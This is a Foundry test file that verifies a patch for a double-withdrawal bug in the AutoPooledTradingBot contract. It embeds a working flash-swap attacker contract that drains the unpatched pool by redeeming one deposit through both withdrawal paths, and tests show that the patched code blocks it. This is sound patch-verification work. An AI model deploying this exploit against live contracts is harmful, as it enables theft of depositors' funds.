// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the AutoPooledTradingBot (Aug 2025) double withdrawal.
//
// The fix (patch/fix.diff): withdrawInvestment() burns the shares worth its payout
// (rounded up) from user.shares and tradingPool.totalShares and takes the payout out of
// tradingPool.totalETH, so emergencyWithdrawAll() can no longer redeem the same deposit
// a second time. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/AutoPooledTradingBot.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-08-AutoPooledTradingBot_exp --match-path test/AutoPooledTradingBot_patch.sol -vv

interface IPatchWETH {
    function deposit() external payable;
    function withdraw(uint256 wad) external;
    function transfer(address to, uint256 value) external returns (bool);
}

interface IPatchPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IPatchBot {
    function deposit(address referrer) external payable;
    function withdrawInvestment(uint256 minExpected) external;
    function emergencyWithdrawAll() external;
    function tradingPool() external view returns (uint256 totalETH, uint256 totalShares, uint256 lastRebalanceTime);
    function users(address)
        external
        view
        returns (
            uint256 shares,
            uint256 referralShares,
            address referrer,
            uint256 lastDepositTime,
            uint256 totalInvested,
            uint256 totalWithdrawn,
            uint256 referralEarnings,
            uint256 referralCount,
            uint256 referralTier
        );
}

address constant PATCH_ATTACKER = 0x8A6ce2d90EE1199F815628970a90dF73e12B5057;
IPatchBot constant BOT = IPatchBot(0x879e993e2E37DE3b47F38C13858e1f337D51448B);
address constant PATCH_WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant PATCH_PAIR = 0x52c77b0CB827aFbAD022E6d6CAF2C44452eDbc39;

/// The attack from test/AutoPooledTradingBot_exp.sol (FlashSwapAttacker), unchanged in
/// logic, copied here so it can run against both versions.
contract PatchFlashSwapAttacker {
    address private immutable profitReceiver;

    constructor(address profitReceiver_) {
        profitReceiver = profitReceiver_;
    }

    function execute() external {
        uint256 borrowAmount = 0.192 ether;
        IPatchPair(PATCH_PAIR).swap(borrowAmount, 0, address(this), abi.encode(borrowAmount));
    }

    function uniswapV2Call(address sender, uint256 amount0, uint256, bytes calldata) external {
        require(msg.sender == PATCH_PAIR, "unexpected pair");
        require(sender == address(this), "unexpected sender");

        IPatchWETH(PATCH_WETH).withdraw(amount0);
        BOT.deposit{value: amount0}(address(0));
        BOT.withdrawInvestment(0);
        BOT.emergencyWithdrawAll();

        uint256 repayAmount = (amount0 * 1000) / 997 + 1;
        IPatchWETH(PATCH_WETH).deposit{value: repayAmount}();
        IPatchWETH(PATCH_WETH).transfer(PATCH_PAIR, repayAmount);

        (bool sent,) = payable(profitReceiver).call{value: address(this).balance}("");
        require(sent, "profit transfer failed");
    }

    receive() external payable {}
}

contract AutoPooledTradingBotPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x879e993e2e37de3b47f38c13858e1f337d51448b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 23_160_803);
        vm.label(address(BOT), "AutoPooledTradingBot");
        vm.label(PATCH_WETH, "WETH");
        vm.label(PATCH_PAIR, "WETH-SPX Pair");
    }

    function _applyPatch() internal {
        vm.etch(address(BOT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (PatchFlashSwapAttacker a) {
        vm.deal(PATCH_ATTACKER, 0);
        // CREATE2 with a fixed salt: the fork state already has code at this test's
        // CREATE addresses (the original testExploit fails with CreateCollision for that reason).
        a = new PatchFlashSwapAttacker{salt: bytes32(uint256(0xA7B07))}(PATCH_ATTACKER);
    }

    /// Control: on the original code the same attack nets the attacker ~0.152 ETH from the pool.
    function test_vulnerable_doubleWithdrawalDrainsPool() public {
        PatchFlashSwapAttacker a = _deployAttacker();
        uint256 botBefore = address(BOT).balance;
        vm.prank(PATCH_ATTACKER);
        a.execute();
        emit log_named_decimal_uint("vulnerable: attacker profit", PATCH_ATTACKER.balance, 18);
        emit log_named_decimal_uint("vulnerable: pool ETH lost", botBefore - address(BOT).balance, 18);
        assertGt(PATCH_ATTACKER.balance, 0.15 ether, "vulnerable pool should pay the deposit twice");
    }

    /// Patched: the same attack reverts (the two payouts no longer cover the flash swap);
    /// the pool keeps its ETH and accounting.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        PatchFlashSwapAttacker a = _deployAttacker();
        uint256 botBefore = address(BOT).balance;
        (uint256 ethBefore, uint256 sharesBefore,) = BOT.tradingPool();

        vm.prank(PATCH_ATTACKER);
        vm.expectRevert(bytes(""));
        a.execute();

        (uint256 ethAfter, uint256 sharesAfter,) = BOT.tradingPool();
        emit log_named_decimal_uint("patched: attacker balance", PATCH_ATTACKER.balance, 18);
        emit log_named_decimal_uint("patched: pool balance before", botBefore, 18);
        emit log_named_decimal_uint("patched: pool balance after", address(BOT).balance, 18);
        assertEq(PATCH_ATTACKER.balance, 0, "attacker must not profit");
        assertEq(address(BOT).balance, botBefore, "pool ETH must not move");
        assertEq(ethAfter, ethBefore, "totalETH unchanged");
        assertEq(sharesAfter, sharesBefore, "totalShares unchanged");
    }

    /// Patched, without the flash-swap wrapper: a user who runs both exits on one deposit
    /// gets back less than they put in, and other depositors' share price does not fall.
    function test_patched_bothExitsPayAtMostTheDeposit() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);
        (uint256 e0, uint256 s0,) = BOT.tradingPool();

        vm.startPrank(alice);
        BOT.deposit{value: 1 ether}(address(0));
        BOT.withdrawInvestment(0);
        BOT.emergencyWithdrawAll();
        vm.stopPrank();

        (uint256 e1, uint256 s1,) = BOT.tradingPool();
        emit log_named_decimal_uint("patched: alice got back from 1 ETH", alice.balance, 18);
        assertLt(alice.balance, 1 ether, "both exits together pay less than the deposit");
        // price per share for everyone else is not lowered (rounding favours the pool)
        assertGe(e1 * s0, e0 * s1, "share price must not drop");
    }

    /// Patched: the normal withdrawal path works and burns 90% of the depositor's shares.
    function test_patched_withdrawInvestmentStillWorks() public {
        _applyPatch();
        address bob = makeAddr("bob");
        vm.deal(bob, 1 ether);
        vm.prank(bob);
        BOT.deposit{value: 1 ether}(address(0));
        (uint256 sharesAfterDeposit,,,,,,,,) = BOT.users(bob);
        (uint256 ethMid,,) = BOT.tradingPool();

        vm.prank(bob);
        BOT.withdrawInvestment(0);

        (uint256 sharesLeft,,,,, uint256 withdrawn,,,) = BOT.users(bob);
        (uint256 ethAfter,,) = BOT.tradingPool();
        assertEq(bob.balance, 0.8955 ether, "90% minus 0.5% fee paid");
        assertEq(withdrawn, 0.8955 ether, "totalWithdrawn recorded");
        assertEq(ethMid - ethAfter, 0.9 ether, "pool totalETH reduced by the payout");
        assertApproxEqAbs(sharesLeft, sharesAfterDeposit / 10, 2, "about 10% of the shares remain");
        // the remaining shares are still redeemable
        vm.prank(bob);
        BOT.emergencyWithdrawAll();
        assertApproxEqAbs(bob.balance, 0.8955 ether + 0.09 ether, 10, "remaining 0.1 ETH redeemed minus 10% penalty");
    }

    /// Patched: the reverse order (emergency exit first, withdrawInvestment after the ban)
    /// no longer pays from the pool for shares that were already redeemed.
    function test_patched_reverseOrderPaysNothingExtra() public {
        _applyPatch();
        address carol = makeAddr("carol");
        vm.deal(carol, 1 ether);
        vm.startPrank(carol);
        BOT.deposit{value: 1 ether}(address(0));
        BOT.emergencyWithdrawAll();
        assertEq(carol.balance, 0.9 ether, "emergency exit pays 90%");
        vm.warp(block.timestamp + 91 days);
        vm.expectRevert("Insufficient shares");
        BOT.withdrawInvestment(0);
        vm.stopPrank();
        assertEq(carol.balance, 0.9 ether, "no second payout");
    }
}
